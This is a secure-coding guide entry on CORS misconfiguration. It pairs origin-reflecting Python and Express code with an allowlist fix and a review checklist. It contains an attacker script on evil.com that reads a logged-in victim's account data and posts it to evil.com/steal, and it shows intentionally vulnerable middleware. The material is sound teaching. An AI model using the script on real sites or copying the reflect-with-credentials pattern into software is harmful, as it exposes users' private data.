# 17. CORS MISCONFIGURATION

**OWASP Category:** A01:2021 — Broken Access Control
**PortSwigger Lab:** CORS
**CWE:** CWE-942

---

## The Vulnerable Code

```python
# VULNERABLE — Reflects any origin

class CORSMiddleware:
    def __call__(self, request):
        response = self.get_response(request)

        # Problem: Reflects the attacker's origin as allowed
        origin = request.headers.get('Origin', '')
        response['Access-Control-Allow-Origin'] = origin  # Any origin!
        response['Access-Control-Allow-Credentials'] = 'true'

        return response
```

```javascript
// VULNERABLE — Express CORS with wildcard + credentials
const cors = require('cors');

app.use(cors({
    origin: true,  // Reflects any origin
    credentials: true  // Sends cookies cross-origin
}));
```

**What an attacker does:**

```javascript
// Attacker's page on evil.com
// Victim visits evil.com while logged into target.com

fetch('https://target.com/api/account', {
    credentials: 'include'  // Sends victim's cookies
})
.then(r => r.json())
.then(data => {
    // Steal victim's account data
    fetch('https://evil.com/steal', {
        method: 'POST',
        body: JSON.stringify(data)
    });
});

// This works because:
// Request includes Origin: https://evil.com
// Server reflects: Access-Control-Allow-Origin: https://evil.com
// Server includes: Access-Control-Allow-Credentials: true
// Browser allows evil.com to read the response
```

---

## Fix — Strict Origin Allowlist

```python
# FIXED — Explicit origin allowlist

ALLOWED_ORIGINS = {
    'https://shop.example.com',
    'https://admin.example.com',
    'https://mobile.example.com'
}

class CORSMiddleware:
    def __call__(self, request):
        response = self.get_response(request)

        origin = request.headers.get('Origin', '')

        if origin in ALLOWED_ORIGINS:
            response['Access-Control-Allow-Origin'] = origin
            response['Access-Control-Allow-Credentials'] = 'true'
            response['Access-Control-Allow-Methods'] = 'GET, POST, OPTIONS'
            response['Access-Control-Allow-Headers'] = 'Content-Type, Authorization'
            response['Access-Control-Max-Age'] = '3600'
            response['Vary'] = 'Origin'  # Important for caching

        # If origin not in allowlist — no CORS headers
        # Browser blocks the cross-origin request

        return response
```

**Source Code Review Checklist for CORS:**

```
☐ Search for Access-Control-Allow-Origin with wildcard or reflection
☐ Check if Allow-Credentials: true is used with reflected origin
☐ Verify origin validation uses exact match, not substring/regex
☐ Check for null origin acceptance (sandbox, data: URIs)
☐ Look for .endsWith() checks — evil-example.com bypasses example.com check
☐ Verify Vary: Origin header is set (caching correctness)
```
